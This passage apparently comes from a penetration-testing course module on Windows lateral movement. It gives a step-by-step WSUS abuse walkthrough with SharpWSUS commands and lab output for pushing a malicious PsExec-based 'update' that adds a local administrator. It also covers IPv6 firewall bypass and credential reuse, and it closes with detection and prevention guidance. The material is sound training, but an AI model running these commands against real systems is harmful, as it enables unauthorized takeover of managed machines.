If you see `http-title: MeshCentral - Login`, you've found it.
The agent-based architecture means even systems with most ports blocked may still maintain an outbound connection to the management server on 443. Compromise the management server, control every managed endpoint.
The same logic applies to PDQ Deploy, ManageEngine Desktop Central, Kaseya VSA, SCCM, Intune, SolarWinds Orion — any centralized management tool is a lateral movement goldmine if you can get credentials for it.
---
## WSUS — Windows Server Update Services
WSUS distributes Microsoft patches across a corporate network. Machines check in with the WSUS server to pull approved updates. If you control the WSUS server, you can push a malicious "update" to any machine that trusts it. Classic indirect lateral movement.
![Diagram showing SRV01 and SRV02 both pulling updates from a WSUS server](../images/m05_000.png)
Why WSUS matters — one compromised update server reaches every client that trusts it
### WSUS Rights
To abuse WSUS, you need admin access to the WSUS server itself — either through the **Administrators** group or the **WSUS Administrators** group. The target machines just need to be configured to pull updates from that WSUS server.
### Enumeration
Check if a machine is configured to use a WSUS server by querying the registry:
```powershell
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer

# Output
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
    WUServer    REG_SZ    http://wsus.inlanefreight.local:8530
```
Or use SharpWSUS:
```powershell
.\SharpWSUS.exe locate

[*] Action: Locate WSUS Server
WSUS Server: http://wsus.inlanefreight.local:8530
[*] Locate complete
```
Once you're on the WSUS server, inspect what machines it manages:
```powershell
.\SharpWSUS.exe inspect

[*] Action: Inspect WSUS Server

################# WSUS Server Enumeration via SQL ##################
ServerName, WSUSPortNumber, WSUSContentLocation
-----------------------------------------------
WSUS, 8530, C:\WSUS\WsusContent

####################### Computer Enumeration #######################
ComputerName, IPAddress, OSVersion, LastCheckInTime
---------------------------------------------------
sccm.inlanefreight.local, 172.20.0.25, 10.0.17763.2510, ...
dc01.inlanefreight.local, 172.20.0.10, 10.0.17763.2510, ...
srv01.inlanefreight.local, 172.20.0.51, 10.0.17763.2510, ...
```
### SharpWSUS — Creating a Malicious Update
WSUS only distributes Microsoft-signed binaries. The trick: use `PsExec64.exe` from Sysinternals (which is Microsoft-signed) as your "update payload," and pass your actual command as its arguments.
#### Step 1: Create the Malicious Patch
```powershell
.\SharpWSUS.exe create /payload:"C:\Tools\sysinternals\PSExec64.exe" /args:"-accepteula -s -d cmd.exe /c <COMMAND>" /title:"<UPDATE_TITLE>"
```
Lab example — adding filiplain to the Administrators group on the target:
```powershell
.\SharpWSUS.exe create /payload:"C:\Tools\sysinternals\PSExec64.exe" /args:"-accepteula -s -d cmd.exe /c net localgroup Administrators filiplain /add" /title:"NewAccountUpdate"

[*] Creating patch to use the following:
[*] Payload: PSExec.exe
[*] Arguments: -accepteula -s -d cmd.exe /c 'net localgroup Administrators filiplain /add'

Update Revision ID: 101472
PrepareBundle Revision ID: 101473

[*] Update created - When ready to deploy use the following command:
[*] SharpWSUS.exe approve /updateid:812772ce-0d8b-414b-823b-2cbc97d76126 /computername:Target.FQDN /groupname:"Group Name"
```
The output gives you the exact `approve`, `check`, and `delete` commands. Save the update ID.
#### Step 2: Approve the Update
```powershell
.\SharpWSUS.exe approve /updateid:<UPDATE_ID> /computername:<TARGET_FQDN> /groupname:"<GROUP_NAME>"
```
Lab example:
```powershell
.\SharpWSUS.exe approve /updateid:812772ce-0d8b-414b-823b-2cbc97d76126 /computername:srv01.inlanefreight.local /groupname:"FastUpdates"

[*] Action: Approve Update
Targeting srv01.inlanefreight.local
Group Created: FastUpdates
Added Computer To Group
Approved Update
[*] Approve complete
```
#### Step 3: Wait and Check
```powershell
.\SharpWSUS.exe check /updateid:<UPDATE_ID> /computername:<TARGET_FQDN>
```
The target machine needs to check for updates. This can take time. If you have access to the target, you can force an update check through Settings > Windows Update > Check for Updates.
Verify the command executed:
```powershell
net localgroup administrators
# Should now include INLANEFREIGHT\Filiplain
```
### Manual Approval (When SharpWSUS Fails)
Sometimes SharpWSUS can't automatically approve the update, or the PSExec binary fails to upload. In that case, approve it manually through the WSUS console.
![WSUS console showing the injected update pending approval under Security Updates](../images/m05_013.png)
The malicious update sitting in Security Updates, waiting for approval
- Open **Windows Server Update Services** GUI
- Navigate to **All Updates** (set Approval to "Unapproved," Status to "Any")
- Find your update by title (e.g., "NewAccountUpdate")
- Right-click → **Approve** → select **All Computers** → **Approved for Install**
If the PSExec64.exe download fails (common with non-Administrators WSUS accounts), check Event Viewer for Event ID **364** ("Content file download failed"):
```powershell
Get-WinEvent -LogName Application | Where-Object { $_.Id -eq 364 } | fl

# Look for the Destination File path:
# C:\WSUS\WsusContent\02\0098C79E1404B4399BF0E686D88DBF052269A302.exe
```
Manually copy PsExec64.exe to that location with the expected filename:
```powershell
copy C:\Tools\sysinternals\PSExec64.exe C:\WSUS\WsusContent\02\0098C79E1404B4399BF0E686D88DBF052269A302.exe
```
Then go back to the WSUS GUI and click **Retry Download**.
### Cleanup
Always clean up after yourself. Delete the malicious update and the group SharpWSUS created:
```powershell
.\SharpWSUS.exe delete /updateid:<UPDATE_ID> /computername:<TARGET_FQDN> /groupname:"<GROUP_NAME>"
```

```powershell
.\SharpWSUS.exe delete /updateid:812772ce-0d8b-414b-823b-2cbc97d76126 /computername:srv01.inlanefreight.local /groupname:"FastUpdates"

[*] Action: Delete Update
[*] Update declined.
[*] Update deleted.
Removed Computer From Group
Remove Group
[*] Delete complete
```
#### Alternative WSUS Abuse Tools
| Tool | Language | Description |
| --- | --- | --- |
| [SharpWSUS](https://github.com/nettitude/SharpWSUS) | C# | Create, approve, check, delete malicious updates |
| [WSUSpendu](https://github.com/AlsidOfficial/WSUSpendu) | PowerShell | Inject malicious updates into a WSUS server |
| [Thunder_Woosus](https://github.com/ise-uiuc/Thunder_Woosus) | C# | Manipulate WSUS updates for command execution |
At the time of writing, there are no equivalent tools that work purely from Linux.
---
## General Considerations
Lateral movement isn't limited to the techniques listed above. Every network is different, and some of the best lateral movement opportunities come from understanding the specific services and software deployed in the environment.
Things to look for:
- Development environments running code from accessible servers
- Applications loading DLLs from shared folders (DLL hijacking)
- MSSQL servers executing queries from config files
- Inventory software that can execute PowerShell across the domain
### User Privileges
Admin rights aren't always required. WinRM, RDP, WMI, DCOM, SSH — all of these can be used by non-administrators if they have the right group memberships. Test every credential against every service.
### Non-Default Ports
Admins change default ports. Use `netstat` to find unexpected listeners:
```powershell
netstat -ano

# If you see an unfamiliar port (e.g., 23389):
tasklist /svc /FI "PID eq <PID>"
```
Lab example — port 23389 is actually TermService (RDP):
```powershell
PS C:\Tools> netstat -ano | findstr 23389
  TCP    0.0.0.0:23389     0.0.0.0:0     LISTENING     336

PS C:\Tools> tasklist /svc /FI "PID eq 336"
Image Name       PID  Services
svchost.exe      336  TermService
```
### IPv6 Bypass
IPv6 is enabled by default on Windows. If firewalls only filter IPv4 traffic, IPv6 might be completely unblocked. Use the IPv6 address in brackets:
```powershell
# WinRM over IPv6
Enter-PSSession -ComputerName [dead:beef::647f:620f:3a1a:e978] -Authentication Negotiate

# RDP over IPv6
xfreerdp /v:[dead:beef::647f:620f:3a1a:e978] /u:<USER> /p:<PASSWORD>
```
### Credentials
Credential pillaging is half the battle. Check the Windows Privilege Escalation module for methods. Successful lateral movement almost always depends on finding and reusing credentials — passwords in config files, cached hashes, Kerberos tickets, SSH keys, browser-stored logins.
---
## Detection
### Authentication Log Monitoring
Windows Event IDs to watch:
| Event ID | Description |
| --- | --- |
| 4624 | Successful logon |
| 4625 | Failed logon |
| 4648 | Logon with explicit credentials (runas) |
| 4672 | Special privileges assigned (admin logon) |
Filter for these in Event Viewer: **Windows Logs → Security → Filter Current Log**. Look for logins from unexpected IPs, at odd hours, or with unusual logon types (Type 3 = network, Type 10 = RDP).
Doing this manually doesn't scale. Use a SIEM (Splunk, Elastic, Sentinel) to correlate and alert on anomalous patterns.
### Honeypots and Deception
Deploy fake services to catch attackers:
- [**KFSensor**](https://www.keyfocus.net/kfsensor/) — Windows honeypot that simulates services
- [**sshesame**](https://github.com/jaksi/sshesame) — Fake SSH server that logs everything
- Fake SMB shares with canary files
When someone interacts with a honeypot, it's a strong indicator of compromise — legitimate users should never touch these systems.
### Network Traffic Analysis
Look for lateral communication between systems that don't normally talk to each other. Tools like Wireshark and Microsoft Network Monitor can capture this, but EDR solutions are better at real-time detection.
### EDR (Endpoint Detection and Response)
EDR agents monitor process creation, command-line arguments, network connections, and file operations on every endpoint. They can detect the execution of tools like PsExec, PowerShell remoting, WMI commands, and DCOM instantiation. Most modern EDR products flag or block these patterns out of the box.
## Prevention
### Network Segmentation
Divide the network into isolated segments with strict access controls between them. If an attacker compromises a workstation in the user subnet, segmentation prevents them from directly reaching servers in the database subnet.
### Least Privilege
Don't give users more access than they need. Use AD groups and GPOs to enforce this. If a user account gets compromised, least privilege limits how far the attacker can move.
### Zero Trust
Verify every access request regardless of where it originates. Azure AD Conditional Access policies, micro-segmentation, continuous authentication. No implicit trust based on network location.
